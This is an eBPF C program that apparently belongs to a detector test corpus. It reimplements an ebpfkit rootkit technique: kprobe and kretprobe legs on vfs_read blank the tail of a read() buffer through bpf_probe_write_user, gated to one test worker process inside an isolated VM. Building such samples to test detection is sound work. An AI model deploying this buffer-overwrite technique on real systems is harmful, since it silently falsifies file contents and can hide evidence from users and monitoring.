// read_overwrite.bpf.c — hide content from read() by editing the buffer.
// Loadable-corpus rewrite (Task 8,
// docs/superpowers/specs/2026-11-28-loadable-corpus-design.md).
//
// Technique (ebpfkit's, unchanged): after read() fills the user buffer,
// overwrite the bytes to remove/blank the content to be hidden. This is a
// userspace memory write -> bpf_probe_write_user (ID 36), the flagged helper.
// Surgical hiding of content in the MIDDLE of a read requires this — there is
// no buffer-free way to excise an interior region. Here the deed blanks the
// TAIL of the worker's read (the last 16 bytes).
//
// Helper-id map (preserved EXACTLY):
//   #36 bpf_probe_write_user   blank the received bytes      <- the deed
//   #14 bpf_get_current_pid_tgid  worker correlation key
//   #2  bpf_map_update_elem    stash the worker's buffer ptr at read entry
//   #1  bpf_map_lookup_elem    recover it at read return
//   #3  bpf_map_delete_elem    drop it after the deed
//   #16 bpf_get_current_comm   [added by the rewrite] worker gate. Unwatched:
//        caught/caught unchanged (it keys on #36).
// Section preserved EXACTLY: kprobe/hide_read_overwrite — the ENTRY leg
// (stash the buffer pointer). Program name preserved: hide_read_overwrite.
//
// CO-RE rewrite changes: the original was a one-leg static demo (the buffer
// address was a stand-in global); a real blank-after-fill needs two legs, so
// the rewrite adds the RETURN leg program hide_read_overwrite_ret in a NEW
// section (kretprobe/vfs_read — a section/program that carries no
// name-keyed rule: no watched id, no fmod_ret prefix, no kfunc). The entry
// leg keeps the original's section, program name and helper ids; the return
// leg re-reads #14/#1/#3/#36 (all present in the original's corpus family,
// none new to the verdict). The inflight stash becomes a REAL libbpf hash
// map (SEC(".maps"), BPF_MAP_TYPE_HASH).
//
// Deed (manifest isolated-vm/deed/manifests/hide-deny/read-content/read_overwrite.manifest.json):
// setup writes the plant file (canary head + tail), `worker-read` runs a
// python worker (comm "denywrk") that raw read(2)s the plant file into its
// buffer. vfs_read entry stashes the buffer address; at vfs_read return the
// program blanks the LAST 16 received bytes with zeroes (#36). The worker
// captures what it received; `verify-blanked` asserts the received tail is
// zeroed AND the intact tail canary is NOT present -> DEED_OK.
//
// Attach: entry leg kprobe vfs_read, return leg kretprobe vfs_read (different
// types, so the manifest's two attach specs satisfy the batch rule).

#include "vmlinux-local.h"
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>

char LICENSE[] SEC("license") = "GPL";

/* attacker-chosen replacement bytes: zeroes (the original's blanks[16]) */
static const char blanks[16] = {};

/* pid -> worker read() buffer address, stashed at read entry */
struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 64);
	__type(key, __u32);
	__type(value, __u64);
} inflight SEC(".maps");

static __always_inline int is_worker(void)
{
	char comm[16] = {};

	bpf_get_current_comm(&comm, sizeof(comm));            /* 16 — added worker gate */
	return comm[0]=='d' && comm[1]=='e' && comm[2]=='n' && comm[3]=='y' &&
	       comm[4]=='w' && comm[5]=='r' && comm[6]=='k' && comm[7]=='\0';
}

SEC("kprobe/hide_read_overwrite")
int BPF_KPROBE(hide_read_overwrite, struct file *file,
               char *buf, unsigned long count)
{
	__u64 pid_tgid = bpf_get_current_pid_tgid();           /* 14 — target context */
	__u32 pid = pid_tgid;
	__u64 addr = (unsigned long)buf;

	(void)count; (void)file;
	if (!pid || !is_worker())
		return 0;
	bpf_map_update_elem(&inflight, &pid, &addr, BPF_ANY);   /* 2 — stash the buffer ptr */
	return pid_tgid >> 32;
}

SEC("kretprobe/vfs_read")
int BPF_KPROBE(hide_read_overwrite_ret, struct file *file,
               char *buf, unsigned long count)
{
	__u64 pid_tgid = bpf_get_current_pid_tgid();           /* 14 — correlation key */
	__u32 pid = pid_tgid;
	__u64 *addrp;
	long ret = PT_REGS_RC(ctx);
	__u64 dst;

	(void)file; (void)buf; (void)count;
	if (!pid || !is_worker())
		return 0;
	addrp = bpf_map_lookup_elem(&inflight, &pid);          /* 1 — recover the ptr */
	if (!addrp || ret < (long)sizeof(blanks))
		return 0;
	dst = *addrp + (unsigned long)ret - sizeof(blanks);
	bpf_map_delete_elem(&inflight, &pid);                  /* 3 — drop it after the deed */
	/* #36 — blank the tail the worker is about to see */
	bpf_probe_write_user((void *)dst, blanks, sizeof(blanks));
	return 0;
}